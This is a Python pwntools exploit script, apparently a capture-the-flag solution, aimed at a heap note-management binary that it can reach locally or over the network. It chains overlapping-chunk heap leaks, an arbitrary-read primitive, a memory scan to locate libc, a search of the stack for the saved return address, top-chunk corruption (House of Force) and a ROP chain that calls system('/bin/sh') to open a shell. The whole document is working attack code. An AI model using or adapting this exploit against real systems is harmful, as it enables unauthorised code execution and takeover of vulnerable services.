#!/usr/bin/env python3
from pwn import *
import os, sys, glob, time

context.arch='amd64'
context.log_level=os.getenv('LOG','info')
context.timeout=float(os.getenv('TIMEOUT','5'))

BIN='./prob'
if len(sys.argv)>=2 and not (len(sys.argv)==3 and sys.argv[2].isdigit()):
    BIN=sys.argv[1]
BIN=os.path.abspath(BIN); BIN_DIR=os.path.dirname(BIN)

def first_existing(xs):
    for x in xs:
        if x and os.path.exists(x): return os.path.abspath(x)
    return None

def first_glob(pats):
    for pat in pats:
        g=sorted(glob.glob(pat))
        if g: return os.path.abspath(g[0])
    return None

LIBC_FILE=first_existing([os.getenv('LIBC',''), os.path.join(BIN_DIR,'libc.so.6'), os.path.join(os.getcwd(),'libc.so.6')]) or first_glob([os.path.join(BIN_DIR,'libc.so*'), os.path.join(os.getcwd(),'libc.so*'), '/mnt/data/libc.so*'])
if not LIBC_FILE:
    log.failure('put libc.so.6 in cwd or pass LIBC=./libc.so.6'); sys.exit(1)
libc=ELF(LIBC_FILE, checksec=False)


def start():
    if len(sys.argv)==3 and sys.argv[2].isdigit(): return remote(sys.argv[1], int(sys.argv[2]))
    return process(BIN)

p=start(); p.recvuntil(b'cmd > ')

def cmd(c): p.sendline(str(c).encode() if isinstance(c,int) else c)
def sla(x,y): p.sendlineafter(x, str(y).encode() if isinstance(y,int) else y)
def switch(i): cmd(0); sla(b'Book: ', i); p.recvuntil(b'cmd > ')
def write_note(slot,size,data):
    assert len(data)<=size
    cmd(1); sla(b'slot: ',slot); sla(b'size: ',size); p.sendafter(b'data: ',data); p.recvuntil(b'cmd > ')
def erase(slot): cmd(3); sla(b'slot: ',slot); p.recvuntil(b'cmd > ')
def read_note(slot): cmd(2); sla(b'slot: ',slot); return p.recvuntil(b'\ncmd > ', drop=True)
def read_note_exact(slot,size): cmd(2); sla(b'slot: ',slot); data=p.recvn(size); p.recvuntil(b'\ncmd > '); return data

def p64x(x): return p64(x & 0xffffffffffffffff)
def u64x(b): return u64(b[:8].ljust(8,b'\0'))
def envint(name,default):
    s=os.getenv(name); return int(s,0) if s else default

# Medium overlap.  N=24 gives 0x370-byte writes, much faster than 4-slot mode but safer than old 0x550.
CTRL_SLOTS=envint('SLOTS',24)
assert 4 <= CTRL_SLOTS <= 32
A_ALSZ=0x30; C_ALSZ=0x30
B_ALSZ=0x10 + CTRL_SLOTS*0x10
A_USZ=A_ALSZ-0x10; B_USZ=B_ALSZ-0x10; C_USZ=C_ALSZ-0x10
OVL1_USZ=A_ALSZ + 2*B_ALSZ + C_ALSZ - 0x10
BOOK1_OFF=A_ALSZ+B_ALSZ+C_ALSZ
BOOK1_HDR=BOOK1_OFF-0x10
CTRL_BYTES=OVL1_USZ-BOOK1_OFF
D0_OFF=0x310 + A_ALSZ+B_ALSZ+C_ALSZ + 0x310 + 0x10
CUR_TOP_AFTER_STAGE1_OFF=D0_OFF + 0x20
log.info(f'layout: B_ALSZ={hex(B_ALSZ)} OVL={hex(OVL1_USZ)} BOOK1_OFF={hex(BOOK1_OFF)} slots={CTRL_SLOTS}')

def make_overlap():
    switch(0)
    write_note(0,A_USZ,b'A'*A_USZ)
    write_note(1,B_USZ,b'B'*B_USZ)
    write_note(2,C_USZ,b'C'*C_USZ)
    switch(1)
    write_note(0,0x20,b'D0'*0x10)
    switch(0)
    erase(0); erase(1); erase(2)
    write_note(0,OVL1_USZ,b'Z')
    leak=read_note(0)
    if len(leak) < BOOK1_OFF+16:
        log.failure(f'leak too short {len(leak)} < {BOOK1_OFF+16}'); p.interactive(); sys.exit(1)
    d0=u64x(leak[BOOK1_OFF+8:BOOK1_OFF+16])
    heap=d0-D0_OFF; top=heap+CUR_TOP_AFTER_STAGE1_OFF
    log.success(f'book1 note0 data = {hex(d0)}')
    log.success(f'Cage heap base   = {hex(heap)}')
    log.success(f'Cage current top = {hex(top)}')
    return heap,top
heap_base,curr_top=make_overlap()

def refill(payload=b''):
    assert len(payload)<=CTRL_BYTES
    buf=bytearray(b'P'*OVL1_USZ)
    buf[BOOK1_HDR:BOOK1_HDR+8]=p64x(C_ALSZ)
    buf[BOOK1_HDR+8:BOOK1_HDR+16]=p64x(0x311)
    buf[BOOK1_OFF:BOOK1_OFF+len(payload)]=payload
    switch(0); erase(0); write_note(0,OVL1_USZ,bytes(buf))

def set_slots(entries):
    assert len(entries)<=CTRL_SLOTS
    refill(b''.join(p64x(sz)+p64x(addr) for addr,sz in entries))

def read_slots(n):
    outs=[]
    # Pipeline only the small read commands; refill is not pipelined.
    p.send(b''.join(b'2\n'+str(i).encode()+b'\n' for i in range(n)))
    for _ in range(n):
        p.recvuntil(b'slot: ')
        outs.append(p.recvuntil(b'\ncmd > ', drop=True))
    return outs

def batch_read(addrs,size):
    set_slots([(a,size) for a in addrs])
    switch(1)
    return read_slots(len(addrs))

def read_maybe(addr,size): return batch_read([addr],size)[0]
def read_exact(addr,size):
    set_slots([(addr,size)]); switch(1); return read_note_exact(0,size)

log.success('arb_read sanity: '+read_maybe(heap_base+0x10,8).hex())

# Scan for the shared-library cluster, not stack.  Step 8 MiB: dependency cluster is usually >8 MiB
# on this Ubuntu/socat setup, then we refine page-by-page around the hit.
SCAN_START=envint('SCAN_START',0x7e0000000000)
SCAN_END=envint('SCAN_END',0x7f0000000000)
SCAN_STEP=envint('SCAN_STEP',0x800000)
REFINE_RADIUS=envint('REFINE_RADIUS',0x2000000)

local_libc_bytes=open(LIBC_FILE,'rb').read()

def looks_like_ptr(x): return 0x700000000000 <= x < 0x800000000000

def find_mapped_cluster():
    log.info(f'scanning lib cluster [{hex(SCAN_START)}, {hex(SCAN_END)}) step={hex(SCAN_STEP)} slots={CTRL_SLOTS}')
    total=(SCAN_END-SCAN_START+SCAN_STEP-1)//SCAN_STEP
    done=0; t0=time.time(); cur=SCAN_START
    while cur < SCAN_END:
        addrs=[cur+i*SCAN_STEP for i in range(CTRL_SLOTS) if cur+i*SCAN_STEP < SCAN_END]
        outs=batch_read(addrs,1)
        for a,o in zip(addrs,outs):
            if o:
                log.success(f'mapped cluster hit {hex(a)} byte={o[:1].hex()}')
                return a
        done += len(addrs)
        if done and done%(CTRL_SLOTS*128)==0:
            rate=done/max(0.001,time.time()-t0)
            log.info(f'lib scan {done}/{total} ({100*done/total:.2f}%), {rate:.1f} probes/s')
        cur += SCAN_STEP*CTRL_SLOTS
    return None

def find_libc_near(hit):
    lo=(hit-REFINE_RADIUS)&~0xfff; hi=(hit+REFINE_RADIUS+0xfff)&~0xfff
    log.info(f'refining ELF pages around [{hex(lo)}, {hex(hi)})')
    pages=list(range(lo,hi,0x1000))
    elf_pages=[]
    for i in range(0,len(pages),CTRL_SLOTS):
        addrs=pages[i:i+CTRL_SLOTS]
        outs=batch_read(addrs,4)
        for a,o in zip(addrs,outs):
            if o==b'\x7fELF':
                elf_pages.append(a)
                log.info(f'ELF header candidate {hex(a)}')
    # Validate libc by comparing bytes at __libc_start_main and checking environ.
    check_off=libc.sym['__libc_start_main']
    local_check=local_libc_bytes[check_off:check_off+0x30]
    for base in elf_pages:
        try:
            b=read_maybe(base+check_off,0x30)
            if b != local_check:
                continue
            envp=u64x(read_maybe(base+libc.sym['environ'],8))
            if looks_like_ptr(envp):
                log.success(f'libc base found: {hex(base)} environ={hex(envp)}')
                return base,envp
        except EOFError:
            raise
        except Exception:
            pass
    log.failure('ELF candidates found but none matched supplied libc')
    return None,None

hit=find_mapped_cluster()
if hit is None:
    log.failure('no mapped cluster found; try wider/different SCAN_START/SCAN_END')
    p.interactive(); sys.exit(1)
libc_base,environ_val=find_libc_near(hit)
if not libc_base:
    p.interactive(); sys.exit(1)
libc.address=libc_base

MAIN_RET_OFFS={0x2a1ca,0x2a280,0x2a285,0x2a28a,0x2a2f3,0x2a33a}
if '__libc_start_main' in libc.sym:
    s=libc.sym['__libc_start_main']
    for add in (0x80,0x85,0x8a,0xf3,0x13a): MAIN_RET_OFFS.add(s+add)

def find_saved_rip(stack_near):
    lo=(stack_near-envint('STACK_BACK',0x8000))&~0xfff
    hi=(stack_near+envint('STACK_FWD',0x2000)+0xfff)&~0xfff
    log.info(f'dumping stack near environ [{hex(lo)}, {hex(hi)})')
    for page in range(lo,hi,0x1000):
        data=read_exact(page,0x1000)
        for off in range(0,0x1000-7,8):
            val=u64x(data[off:off+8])
            for roff in MAIN_RET_OFFS:
                if val == libc_base + roff:
                    slot=page+off
                    log.success(f'main saved RIP slot = {hex(slot)} val={hex(val)} off={hex(roff)}')
                    return slot
    return None
saved_rip=find_saved_rip(environ_val)
if not saved_rip:
    log.failure('could not find saved RIP near environ; increase STACK_BACK')
    p.interactive(); sys.exit(1)

# Corrupt top with a small second overlap.
def corrupt_top_size():
    switch(0)
    write_note(3,0x20,b'a'*0x20); write_note(4,0x40,b'b'*0x40); write_note(5,0x20,b'c'*0x20); write_note(6,0x20,b'd'*0x20)
    erase(3); erase(4); erase(5)
    buf=bytearray(b'T'*0xf0)
    d_hdr=0xd0-0x30
    buf[d_hdr:d_hdr+8]=p64x(0x30); buf[d_hdr+8:d_hdr+16]=p64x(0x31)
    buf[0xd0:0xd8]=p64x(0x30); buf[0xd8:0xe0]=p64x(0xffffffffffffffff)
    write_note(3,0xf0,bytes(buf))
    new_top=curr_top + 0x30+0x50+0x30+0x30
    log.success(f'top size corrupted; top header = {hex(new_top)}')
    return new_top
new_top=corrupt_top_size()

rop=ROP(libc)
ret=rop.find_gadget(['ret'])[0]
pop_rdi=rop.find_gadget(['pop rdi','ret'])[0]
binsh=next(libc.search(b'/bin/sh\0'))
system=libc.sym['system']
log.info(f'pop_rdi={hex(pop_rdi)} ret={hex(ret)} system={hex(system)} binsh={hex(binsh)}')

target_payload=saved_rip-8
target_header=target_payload-0x10
delta=(target_header-new_top)&0xffffffffffffffff
filler_user_size=delta-0x10
log.success(f'House-of-Force target payload = {hex(target_payload)}')
log.info(f'filler size = {hex(filler_user_size)}')
switch(0)
write_note(7,filler_user_size,b'F')
payload=flat(0xdeadbeefdeadbeef, ret, pop_rdi, binsh, system)
write_note(8,len(payload),payload)
log.success('ROP written; exiting main')
cmd(6)
p.interactive()
